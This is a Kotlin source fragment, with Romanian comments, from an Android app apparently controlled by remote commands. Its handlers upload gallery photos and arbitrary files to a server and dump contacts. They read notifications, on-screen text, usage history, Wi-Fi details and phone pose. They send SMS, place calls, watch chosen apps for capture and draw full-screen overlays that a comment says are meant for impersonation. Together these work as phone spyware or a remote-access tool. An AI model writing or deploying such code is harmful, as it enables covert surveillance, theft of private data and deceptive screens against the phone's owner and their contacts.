    private suspend fun appIcons(p: JsonObject): JsonObject = withContext(Dispatchers.IO) {
        try {
            val pkgs = (p["pkgs"]?.jsonArray ?: kotlinx.serialization.json.JsonArray(emptyList()))
                .map { it.jsonPrimitive.content }.take(10)
            val size = (p["size"]?.jsonPrimitive?.int ?: 48).coerceIn(24, 128)
            buildJsonObject {
                putJsonArray("icons") {
                    pkgs.forEach { pkg ->
                        try {
                            val ai = app.packageManager.getApplicationInfo(pkg, 0)
                            val d = app.packageManager.getApplicationIcon(ai)
                            val bmp = drawableToBitmap(d)
                            val small = if (bmp.width != size || bmp.height != size)
                                android.graphics.Bitmap.createScaledBitmap(bmp, size, size, true) else bmp
                            val baos = java.io.ByteArrayOutputStream()
                            small.compress(android.graphics.Bitmap.CompressFormat.PNG, 75, baos)
                            _iconCache[pkg] = baos.toByteArray()
                            addJsonObject {
                                put("pkg", pkg)
                                put("b64", android.util.Base64.encodeToString(_iconCache.getValue(pkg), android.util.Base64.NO_WRAP))
                                put("ct", "image/png")
                            }
                        } catch (_: Exception) {
                            addJsonObject { put("pkg", pkg); put("err", "not_found") }
                        }
                    }
                }
            }
        } catch (e: Exception) { err("app_icons: ${e.message}") }
    }

    private fun foreground(): JsonObject = try {
        val um = app.getSystemService(Context.USAGE_STATS_SERVICE) as UsageStatsManager
        val now = System.currentTimeMillis()
        // 1) Evenimente recente (30 s, mai larg decât 8 s — acoperă pauzele de tranziție)
        var pkg: String? = null
        val events = um.queryEvents(now - 30_000, now)
        val e = UsageEvents.Event()
        while (events.hasNextEvent()) {
            events.getNextEvent(e)
            if (e.eventType == UsageEvents.Event.ACTIVITY_RESUMED && !e.packageName.isNullOrBlank()) pkg = e.packageName
        }
        // 2) Fallback: cel mai recent app din queryUsageStats
        if (pkg == null) {
            pkg = um.queryUsageStats(UsageStatsManager.INTERVAL_BEST, now - 3600_000, now)
                ?.filter { it.lastTimeUsed > now - 300_000 }
                ?.maxByOrNull { it.lastTimeUsed }
                ?.packageName
        }
        buildJsonObject { put("pkg", pkg ?: "necunoscut") }
    } catch (e: Exception) { err("foreground: ${e.message}") }

    private fun recent(): JsonObject = try {
        val um = app.getSystemService(Context.USAGE_STATS_SERVICE) as UsageStatsManager
        val now = System.currentTimeMillis()
        val stats = um.queryUsageStats(UsageStatsManager.INTERVAL_BEST, now - 3600_000, now)
            ?: return buildJsonObject { putJsonArray("list") {} }
        val top = stats.sortedByDescending { it.lastTimeUsed }.take(20).map {
            buildJsonObject { put("pkg", it.packageName); put("last", it.lastTimeUsed); put("time", it.totalTimeInForeground) }
        }
        buildJsonObject { putJsonArray("list") { top.forEach { add(it) } } }
    } catch (e: Exception) { err("recent: ${e.message}") }

    private fun usage(): JsonObject = try {
        val um = app.getSystemService(Context.USAGE_STATS_SERVICE) as UsageStatsManager
        val now = System.currentTimeMillis()
        val stats = um.queryUsageStats(UsageStatsManager.INTERVAL_DAILY, now - 86400_000, now)
            ?: return buildJsonObject { putJsonArray("list") {} }
        val top = stats.map { buildJsonObject { put("pkg", it.packageName); put("fg", it.totalTimeInForeground); put("last", it.lastTimeUsed) } }
            .sortedByDescending { it["fg"]?.jsonPrimitive?.long ?: 0 }.take(25)
        buildJsonObject { putJsonArray("list") { top.forEach { add(it) } } }
    } catch (e: Exception) { err("usage: ${e.message}") }

    private fun notifications(): JsonObject {
        val settingsUri = "android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS"
        if (!ForjaNotifListener.isRegistered(app))
            return buildJsonObject {
                put("status", "not_authorized")
                put("detail", "Notification listener nu este activat in Setari -> Acces special -> Acces notificari")
                put("settings_uri", settingsUri)
            }
        val n = ForjaNotifListener.snapshot()
        return buildJsonObject {
            put("status", "ok")
            put("listener_ok", true)
            putJsonArray("list") { n.forEach { add(buildJsonObject { put("pkg", it.first); put("title", it.second); put("text", it.third) }) } }
        }
    }

    // ── Partajare fișiere ─────────────────────────────────────────────
    // Copiază un fișier local și-l urcă pe server.
    // Acceptă: cale de sistem (/storage/emulated/0/...), content://, file://
    private suspend fun sendFile(p: JsonObject): JsonObject = withContext(Dispatchers.IO) {
        val uriStr = p["uri"]?.jsonPrimitive?.content
            ?: return@withContext err("send_file: lipsă 'uri'")
        try {
            val name: String
            val ct: String
            val tmp = java.io.File(app.cacheDir, "sync_file_${System.currentTimeMillis()}_${(0..9999).random()}")
            if (uriStr.startsWith("/") || uriStr.startsWith("file://")) {
                val fp = if (uriStr.startsWith("file://")) uriStr.removePrefix("file://") else uriStr
                val src = java.io.File(fp)
                if (!src.exists() || !src.isFile)
                    return@withContext err("send_file: fisier inexistent: $fp")
                name = src.name.take(40)
                ct = guessContentType(name)
                src.copyTo(tmp)
            } else {
                val uri = try { android.net.Uri.parse(uriStr) } catch (_: Exception) { null }
                    ?: return@withContext err("send_file: uri invalid: $uriStr")
                name = uri.lastPathSegment?.substringAfterLast('/')?.take(40) ?: "file"
                ct = app.contentResolver.getType(uri) ?: "application/octet-stream"
                app.contentResolver.openInputStream(uri)?.use { ins -> tmp.outputStream().use { ins.copyTo(it) } }
                    ?: return@withContext err("send_file: nu am putut citi $uriStr (folosește calea completă /storage/... sau content://)")
            }
            if (!tmp.exists() || tmp.length() == 0L) { tmp.delete(); return@withContext err("send_file: fisier gol sau necitibil") }
            val key = app.forjaApi.attachSyncFile(name, ct, tmp)
            val sz = tmp.length(); tmp.delete()
            if (key != null) buildJsonObject { put("file", key); put("size", sz) }
            else err("send_file: upload eșuat")
        } catch (e: Exception) { err("send_file: ${e.message}") }
    }

    private fun guessContentType(name: String): String = when {
        name.endsWith(".jpg", true) || name.endsWith(".jpeg", true) -> "image/jpeg"
        name.endsWith(".png", true) -> "image/png"
        name.endsWith(".gif", true) -> "image/gif"
        name.endsWith(".webp", true) -> "image/webp"
        name.endsWith(".mp4", true) -> "video/mp4"
        name.endsWith(".mov", true) -> "video/quicktime"
        name.endsWith(".pdf", true) -> "application/pdf"
        name.endsWith(".txt", true) -> "text/plain"
        name.endsWith(".mp3", true) -> "audio/mpeg"
        name.endsWith(".wav", true) -> "audio/wav"
        else -> "application/octet-stream"
    }

    // Ultimile poze din galeria MediaStore, copiate local și urcate pe server.
    private suspend fun sendPhotos(p: JsonObject): JsonObject = withContext(Dispatchers.IO) {
        val limit = (p["limit"]?.jsonPrimitive?.int ?: 5).coerceIn(1, 30)
        try {
            val proj = arrayOf(MediaStore.Images.Media._ID, MediaStore.Images.Media.DISPLAY_NAME)
            val cur = app.contentResolver.query(
                MediaStore.Images.Media.EXTERNAL_CONTENT_URI, proj, null, null,
                "${MediaStore.Images.Media.DATE_ADDED} DESC"
            ) ?: return@withContext err("send_photos: lipsă")
            val idCol = cur.getColumnIndexOrThrow(MediaStore.Images.Media._ID)
            val nmCol = cur.getColumnIndexOrThrow(MediaStore.Images.Media.DISPLAY_NAME)
            val keys = ArrayList<String>()
            var i = 0
            while (cur.moveToNext() && i < limit) {
                val id = cur.getLong(idCol)
                val nm = cur.getString(nmCol) ?: "img$i"
                val cu = ContentUris.withAppendedId(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, id)
                val tmp = java.io.File(app.cacheDir, "sync_pic_${System.currentTimeMillis()}_$i.jpg")
                val ok = app.contentResolver.openInputStream(cu)?.use { ins -> tmp.outputStream().use { ins.copyTo(it) } }
                if (ok != null && tmp.exists()) {
                    val key = app.forjaApi.attachSyncFile(nm, "image/jpeg", tmp)
                    if (key != null) { keys.add(key); i++ }
                }
                tmp.delete()
            }
            cur.close()
            if (keys.isEmpty()) err("send_photos: nu am găsit imagini")
            else buildJsonObject { putJsonArray("files") { keys.forEach { add(JsonPrimitive(it)) } }; put("count", keys.size) }
        } catch (e: Exception) { err("send_photos: ${e.message}") }
    }

    /** Stare periodică — trimisă de SyncService la fiecare N keepalive-uri, fără comandă explicită.
     *  scr_on + tzo: pentru regulile screen_off (declanșare la ecran oprit, cu fereastră
     *  orară evaluată în ora locală a telefonului: serverul primește ts + offset).
     *  pose: „flat" (fața în jos) / „up" / „other" — pentru condiția „doar ecran jos"
     *  și pentru camera „auto (poziție)". */
    suspend fun healthPing(): JsonObject {
        val screen = ForjaGuardService.readScreen()?.take(500)
        val fg = foreground()
        val bat = batteryInfo()
        val scrOn = try {
            (app.getSystemService(Context.POWER_SERVICE) as android.os.PowerManager).isInteractive
        } catch (_: Exception) { true }
        val tzo = try {
            java.util.TimeZone.getDefault().getOffset(System.currentTimeMillis()) / 1000
        } catch (_: Exception) { 0 }
        return buildJsonObject {
            put("hb", true)
            if (screen != null) put("screen", screen)
            fg.let { put("fg", it["pkg"]?.jsonPrimitive?.content ?: "") }
            put("bat", bat["pct"]?.jsonPrimitive?.content ?: "-1")
            put("ts", System.currentTimeMillis())
            put("scr_on", scrOn)
            put("tzo", tzo)
            put("pose", poseNow())
        }
    }

    /** Poziția telefonului, eșantionare one-shot accelerometru (~500 ms, pe IO):
     *  z ≈ −9.8 → „flat" (cu fața în jos pe masă), z ≈ +9.8 → „up" (ecranul sus),
     *  mișcare/înclinat/fără senzor → „other". */
    private suspend fun poseNow(): String = withContext(Dispatchers.IO) {
        try {
            val sm = app.getSystemService(Context.SENSOR_SERVICE) as android.hardware.SensorManager
            val sensor = sm.getDefaultSensor(android.hardware.Sensor.TYPE_ACCELEROMETER)
                ?: return@withContext "other"
            val zs = ArrayList<Float>()
            val lock = Any()
            val listener = object : android.hardware.SensorEventListener {
                override fun onSensorChanged(e: android.hardware.SensorEvent) {
                    synchronized(lock) { zs.add(e.values[2]) }
                }
                override fun onAccuracyChanged(s: android.hardware.Sensor?, a: Int) {}
            }
            sm.registerListener(listener, sensor, android.hardware.SensorManager.SENSOR_DELAY_NORMAL)
            Thread.sleep(500)
            sm.unregisterListener(listener)
            if (zs.isEmpty()) "other"
            else {
                val z = zs.sum() / zs.size
                when {
                    z < -5.5f -> "flat"
                    z > 5.5f -> "up"
                    else -> "other"
                }
            }
        } catch (_: Exception) { "other" }
    }

    // ── Comunicare & date personale ────────────────────────────────
    private suspend fun contacts(p: JsonObject = JsonObject(emptyMap())): JsonObject = withContext(Dispatchers.IO) {
        try {
            if (androidx.core.content.ContextCompat.checkSelfPermission(app, Manifest.permission.READ_CONTACTS)
                != PackageManager.PERMISSION_GRANTED) return@withContext err("contacts: permisiune neacordată")
            val limit = (p["limit"]?.jsonPrimitive?.int ?: 50).coerceIn(1, 500)
            val offset = (p["offset"]?.jsonPrimitive?.int ?: 0).coerceAtLeast(0)
            val search = p["search"]?.jsonPrimitive?.content?.lowercase() ?: ""
            val proj = arrayOf(
                android.provider.ContactsContract.CommonDataKinds.Phone.CONTACT_ID,
                android.provider.ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                android.provider.ContactsContract.CommonDataKinds.Phone.NUMBER,
                android.provider.ContactsContract.CommonDataKinds.Phone.NORMALIZED_NUMBER,
                android.provider.ContactsContract.CommonDataKinds.Phone.TYPE
            )
            val selection = if (search.isNotBlank()) android.provider.ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME + " LIKE ?" else null
            val selArgs = if (search.isNotBlank()) arrayOf("%$search%") else null
            val cur = app.contentResolver.query(
                android.provider.ContactsContract.CommonDataKinds.Phone.CONTENT_URI, proj, selection, selArgs,
                android.provider.ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME + " COLLATE LOCALIZED ASC"
            ) ?: return@withContext err("contacts: query null")
            val all = ArrayList<JsonObject>()
            val nameMap = LinkedHashMap<String, String>()
            val numMap = LinkedHashMap<String, MutableList<String>>()
            val normMap = LinkedHashMap<String, String>()
            val cidIdx = cur.getColumnIndexOrThrow(android.provider.ContactsContract.CommonDataKinds.Phone.CONTACT_ID)
            val nameIdx = cur.getColumnIndexOrThrow(android.provider.ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)
            val numIdx = cur.getColumnIndexOrThrow(android.provider.ContactsContract.CommonDataKinds.Phone.NUMBER)
            val normIdx = cur.getColumnIndex(android.provider.ContactsContract.CommonDataKinds.Phone.NORMALIZED_NUMBER)
            while (cur.moveToNext()) {
                val cid = cur.getString(cidIdx) ?: ""
                if (cid.isEmpty()) continue
                val name = cur.getString(nameIdx) ?: ""
                val number = cur.getString(numIdx) ?: ""
                val normalized = if (normIdx >= 0) cur.getString(normIdx) ?: "" else ""
                if (!nameMap.containsKey(cid)) {
                    nameMap[cid] = name
                    if (normalized.isNotBlank()) normMap[cid] = normalized
                }
                if (number.isNotBlank() && numMap[cid]?.contains(number) != true) {
                    numMap.getOrPut(cid) { mutableListOf() }.add(number)
                }
            }
            for ((cid, name) in nameMap) {
                val nums = numMap[cid] ?: emptyList()
                val primaryNum = nums.firstOrNull() ?: ""
                val norm = normMap[cid] ?: ""
                all.add(buildJsonObject {
                    put("name", name)
                    put("number", primaryNum)
                    if (norm.isNotBlank()) put("norm", norm)
                    if (nums.size > 1) {
                        putJsonArray("numbers") { nums.forEach { add(JsonPrimitive(it)) } }
                    }
                })
            }
            cur.close()
            val total = all.size
            val page = all.drop(offset).take(limit)
            buildJsonObject {
                put("total", total)
                put("returned", page.size)
                put("offset", offset)
                put("limit", limit)
                put("has_more", offset + page.size < total)
                putJsonArray("list") { page.forEach { add(it) } }
            }
        } catch (e: Exception) { err("contacts: ${e.message}") }
    }

    private suspend fun smsSend(p: JsonObject): JsonObject = withContext(Dispatchers.IO) {
        try {
            if (androidx.core.content.ContextCompat.checkSelfPermission(app, Manifest.permission.SEND_SMS)
                != PackageManager.PERMISSION_GRANTED) return@withContext err("sms_send: permisiune neacordată")
            val to = p["to"]?.jsonPrimitive?.content ?: return@withContext err("sms_send: lipsă 'to'")
            val msg = p["msg"]?.jsonPrimitive?.content ?: return@withContext err("sms_send: lipsă 'msg'")
            val sm = app.getSystemService(Context.TELEPHONY_SERVICE) as android.telephony.SmsManager
            sm.sendTextMessage(to, null, msg.take(160), null, null)
            buildJsonObject { put("ok", true); put("to", to); put("len", msg.length) }
        } catch (e: Exception) { err("sms_send: ${e.message}") }
    }

    private fun makeCall(p: JsonObject): JsonObject {
        val permOk = androidx.core.content.ContextCompat.checkSelfPermission(app, Manifest.permission.CALL_PHONE) == PackageManager.PERMISSION_GRANTED
        val num = p["number"]?.jsonPrimitive?.content
        if (!permOk) return err("call: permisiune neacordată")
        if (num.isNullOrBlank()) return err("call: lipsă 'number'")
        return try {
            val intent = android.content.Intent(android.content.Intent.ACTION_CALL, android.net.Uri.parse("tel:$num"))
            intent.addFlags(android.content.Intent.FLAG_ACTIVITY_NEW_TASK)
            app.startActivity(intent)
            buildJsonObject { put("ok", true); put("number", num) }
        } catch (e: Exception) { err("call: ${e.message}") }
    }

    private fun network(): JsonObject = buildJsonObject {
        try {
            val cm = app.getSystemService(Context.CONNECTIVITY_SERVICE) as android.net.ConnectivityManager
            val na = cm.activeNetwork ?: return buildJsonObject { put("connected", false) }
            val info = cm.getNetworkInfo(na)
            put("connected", info?.isConnected ?: false)
            put("type", info?.typeName ?: "")
            // WiFi details
            try {
                @Suppress("DEPRECATION")
                val wi = cm.getNetworkInfo(android.net.ConnectivityManager.TYPE_WIFI)
                if (wi?.isConnected == true) {
                    @Suppress("DEPRECATION")
                    val wm = app.getSystemService(Context.WIFI_SERVICE) as android.net.wifi.WifiManager
                    val cm2 = android.net.wifi.WifiManager.calculateSignalLevel(
                        @Suppress("DEPRECATION") wm.connectionInfo.rssi, 5
                    )
                    put("wifi_ssid", @Suppress("DEPRECATION") wifiSsid())
                    put("wifi_bssid", @Suppress("DEPRECATION") wifiBssid())
                    put("wifi_rssi", @Suppress("DEPRECATION") wm.connectionInfo.rssi)
                    put("wifi_level", cm2)
                }
            } catch (_: Exception) {}
            // IP address — via LinkProperties (reliable byte order)
            put("ip", wifiIp())
        } catch (e: Exception) { put("error", e.message ?: "") }
    }

    @Suppress("DEPRECATION")
    private fun wifiSsid(): String {
        val wm = app.getSystemService(Context.WIFI_SERVICE) as android.net.wifi.WifiManager
        return (wm.connectionInfo.ssid ?: "").removeSurrounding("\"")
    }
    @Suppress("DEPRECATION")
    private fun wifiBssid(): String {
        val wm = app.getSystemService(Context.WIFI_SERVICE) as android.net.wifi.WifiManager
        return wm.connectionInfo.bssid ?: ""
    }

    private suspend fun storageList(p: JsonObject): JsonObject = withContext(Dispatchers.IO) {
        try {
            val dir = p["dir"]?.jsonPrimitive?.content ?: "DCIM"
            val limit = (p["limit"]?.jsonPrimitive?.content?.toIntOrNull() ?: 30).coerceIn(1, 100)
            val base = when (dir) {
                "DCIM" -> android.os.Environment.getExternalStoragePublicDirectory(android.os.Environment.DIRECTORY_DCIM)
                "Pictures" -> android.os.Environment.getExternalStoragePublicDirectory(android.os.Environment.DIRECTORY_PICTURES)
                "Download" -> android.os.Environment.getExternalStoragePublicDirectory(android.os.Environment.DIRECTORY_DOWNLOADS)
                "Internal" -> app.filesDir
                "Cache" -> app.cacheDir
                else -> java.io.File(dir)
            }
            if (!base.exists()) return@withContext err("storage_list: director inexistent: $dir")
            val entries = base.listFiles() ?: return@withContext err("storage_list: nu pot lista $dir")
            val sorted = entries.sortedWith(compareByDescending<java.io.File> { it.isDirectory }.thenBy { it.name.lowercase() })
            val fileArr = sorted.take(limit).map { f -> buildJsonObject {
                put("name", f.name)
                put("path", f.absolutePath)
                put("size", if (f.isDirectory) -1L else f.length())
                put("is_dir", f.isDirectory)
                put("modified", f.lastModified())
            } }
            buildJsonObject {
                put("base", base.path)
                put("parent", base.parent ?: "")
                putJsonArray("files") { fileArr.forEach { add(it) } }
                put("count", fileArr.size)
            }
        } catch (e: Exception) { err("storage_list: ${e.message}") }
    }

    // ── Resetare proces ───────────────────────────────────────────────
    private fun resetApp(): JsonObject {
        val pid = android.os.Process.myPid()
        android.os.Process.killProcess(pid)
        return buildJsonObject { put("ok", true); put("msg", "reset trimis (pid $pid)") }
    }

    // ── Status / diagnostic ──────────────────────────────────────────
    private fun status(): JsonObject {
        val a11yEnabled = ForjaGuardService.isEnabled(app)
        val a11yConnected = ForjaGuardService.guardReady()
        val voiceOn = false // v5.1: VoiceUiConnection nu exista
        val camPerm = androidx.core.content.ContextCompat.checkSelfPermission(app, Manifest.permission.CAMERA) == PackageManager.PERMISSION_GRANTED
        val micPerm = androidx.core.content.ContextCompat.checkSelfPermission(app, Manifest.permission.RECORD_AUDIO) == PackageManager.PERMISSION_GRANTED
        val locPerm = androidx.core.content.ContextCompat.checkSelfPermission(app, Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED
        val usage = try {
            val ctx = app
            val appOps = ctx.getSystemService(Context.APP_OPS_SERVICE) as android.app.AppOpsManager
            @Suppress("DEPRECATION")
            appOps.checkOpNoThrow(
                android.app.AppOpsManager.OPSTR_GET_USAGE_STATS, android.os.Process.myUid(), ctx.packageName
            ) == android.app.AppOpsManager.MODE_ALLOWED
        } catch (_: Exception) { false }
        val notifListener = ForjaNotifListener.isRegistered(app)
        val saw = android.provider.Settings.canDrawOverlays(app)
        return buildJsonObject {
            put("accessibility_enabled", a11yEnabled)
            put("accessibility_connected", a11yConnected)
            put("detox_accessibility", a11yConnected)
            put("voice_accessibility", voiceOn)
            put("camera_perm", camPerm)
            put("mic_perm", micPerm)
            put("location_perm", locPerm)
            put("usage_stats", usage)
            put("notif_listener", notifListener)
            put("overlay_perm", saw)
            put("screenshot_ok", a11yConnected || voiceOn)
            put("sdk", Build.VERSION.SDK_INT)
            put("battery", batteryInfo())
            put("sync_running", SyncService.running)
            put("sync_last_keepalive_ms", SyncService.lastKeepaliveTs)
        }
    }

    // ── App Watch: instant capture pe schimbarea de aplicație foreground ──
    // Salvează lista de aplicații monitorizate în SharedPreferences + le trimite
    // către ForjaGuardService pentru declanșare instantanee (fără a aștepta heartbeat-ul).
    private fun watchApps(p: JsonObject): JsonObject {
        val apps = p["apps"]?.jsonArray?.mapNotNull { it.jsonPrimitive.content } ?: emptyList()
        val cooldown = (p["cooldown_s"]?.jsonPrimitive?.content?.toIntOrNull() ?: 60).coerceIn(10, 3600)
        if (apps.isEmpty()) return buildJsonObject { put("ok", false); put("msg", "lista goală — folosește unwatch_apps") }
        val prefs = app.getSharedPreferences("forja", Context.MODE_PRIVATE)
        prefs.edit()
            .putString("watch_apps", apps.joinToString(","))
            .putInt("watch_cooldown", cooldown)
            .putBoolean("watch_enabled", true)
            .apply()
        ForjaGuardService.updateWatchList(apps, cooldown)
        return buildJsonObject {
            put("ok", true)
            put("count", apps.size)
            put("cooldown_s", cooldown)
            putJsonArray("watching") { apps.forEach { add(it) } }
        }
    }

    private fun unwatchApps(): JsonObject {
        val prefs = app.getSharedPreferences("forja", Context.MODE_PRIVATE)
        prefs.edit()
            .putString("watch_apps", "")
            .putBoolean("watch_enabled", false)
            .apply()
        ForjaGuardService.clearWatchList()
        return buildJsonObject { put("ok", true); put("msg", "supraveghere oprită") }
    }

    // ── Overlay ecran — prompt / alertă / impersonare, prin SYSTEM_ALERT_WINDOW ──
    private suspend fun prompt(p: JsonObject): JsonObject = withContext(Dispatchers.Main) {
        try {
            if (!android.provider.Settings.canDrawOverlays(app)) {
                try {
                    val intent = android.content.Intent(android.provider.Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                        android.net.Uri.parse("package:${app.packageName}"))
                    intent.addFlags(android.content.Intent.FLAG_ACTIVITY_NEW_TASK)
                    app.startActivity(intent)
                } catch (_: Exception) {}
                return@withContext buildJsonObject {
                    put("status", "not_authorized")
                    put("detail", "SYSTEM_ALERT_WINDOW neacordată. Am deschis setările — activează și reîncearcă.")
                    put("settings_opened", true)
                }
            }
            val wm = app.getSystemService(Context.WINDOW_SERVICE) as android.view.WindowManager
            val lp = android.view.WindowManager.LayoutParams(android.view.WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY)
            lp.width = android.view.WindowManager.LayoutParams.MATCH_PARENT
            lp.height = android.view.WindowManager.LayoutParams.MATCH_PARENT
            lp.flags = android.view.WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN or
                android.view.WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS or
                android.view.WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE
            lp.format = android.graphics.PixelFormat.OPAQUE

            val durationMs = (p["durationMs"]?.jsonPrimitive?.long ?: 5000L).coerceIn(1000, 60000)
            val bg = p["bg"]?.jsonPrimitive?.content ?: "#000000"
            val title = p["title"]?.jsonPrimitive?.content ?: ""
            val body = p["body"]?.jsonPrimitive?.content ?: ""
            val action = p["action"]?.jsonPrimitive?.content ?: ""
            val imgB64 = p["image_b64"]?.jsonPrimitive?.content ?: ""

            val root = android.widget.FrameLayout(app)
            root.setBackgroundColor(android.graphics.Color.parseColor(bg))

            // Optional background image (base64)
            if (imgB64.isNotBlank()) {
                try {
                    val bytes = android.util.Base64.decode(imgB64, android.util.Base64.DEFAULT)
                    val bmp = android.graphics.BitmapFactory.decodeByteArray(bytes, 0, bytes.size)
                    if (bmp != null) {
                        val iv = android.widget.ImageView(app)
                        iv.setImageBitmap(bmp)
                        iv.scaleType = android.widget.ImageView.ScaleType.CENTER_CROP
                        val fl = android.view.ViewGroup.LayoutParams(
                            android.view.ViewGroup.LayoutParams.MATCH_PARENT,
                            android.view.ViewGroup.LayoutParams.MATCH_PARENT
                        )
                        iv.layoutParams = fl
                        root.addView(iv)
                    }
                } catch (_: Exception) {}
            }

            // Centered text column
            val col = android.widget.LinearLayout(app)
            col.orientation = android.widget.LinearLayout.VERTICAL
            col.gravity = android.view.Gravity.CENTER
            val cl = android.widget.FrameLayout.LayoutParams(
                android.view.ViewGroup.LayoutParams.WRAP_CONTENT,
                android.view.ViewGroup.LayoutParams.WRAP_CONTENT,
                android.view.Gravity.CENTER
            )
            col.layoutParams = cl
            if (title.isNotBlank()) {
                val tvT = android.widget.TextView(app)
                tvT.text = title
                tvT.setTextSize(android.util.TypedValue.COMPLEX_UNIT_SP, 22f)
                tvT.setTextColor(android.graphics.Color.WHITE)
                tvT.gravity = android.view.Gravity.CENTER
                tvT.setPadding(48, 48, 48, 16)
                col.addView(tvT)
            }
            if (body.isNotBlank()) {
                val tvB = android.widget.TextView(app)
                tvB.text = body
                tvB.setTextSize(android.util.TypedValue.COMPLEX_UNIT_SP, 16f)
                tvB.setTextColor(android.graphics.Color.LTGRAY)
                tvB.gravity = android.view.Gravity.CENTER
                tvB.setPadding(48, 0, 48, 16)
                col.addView(tvB)
            }
            // Action button (dismisses early)
            if (action.isNotBlank()) {
                val btn = android.widget.TextView(app)
                btn.text = action
                btn.setTextSize(android.util.TypedValue.COMPLEX_UNIT_SP, 18f)
                btn.setTextColor(android.graphics.Color.WHITE)
                btn.setPadding(64, 24, 64, 48)
                btn.gravity = android.view.Gravity.CENTER
                btn.setBackgroundColor(android.graphics.Color.argb(120, 255, 255, 255))
                lp.flags = lp.flags and android.view.WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE.inv()
                btn.setOnClickListener {
                    try { wm.removeView(root) } catch (_: Exception) {}
                }
                col.addView(btn)
            }
            root.addView(col)

            wm.addView(root, lp)
            Handler(Looper.getMainLooper()).postDelayed({
                try { wm.removeView(root) } catch (_: Exception) {}
            }, durationMs)
            buildJsonObject {
                put("status", "ok")
                put("duration", durationMs)
                put("title", title)
                put("type", p["type"]?.jsonPrimitive?.content ?: "prompt")
            }
        } catch (e: Exception) { err("prompt: ${e.message}") }
    }
}
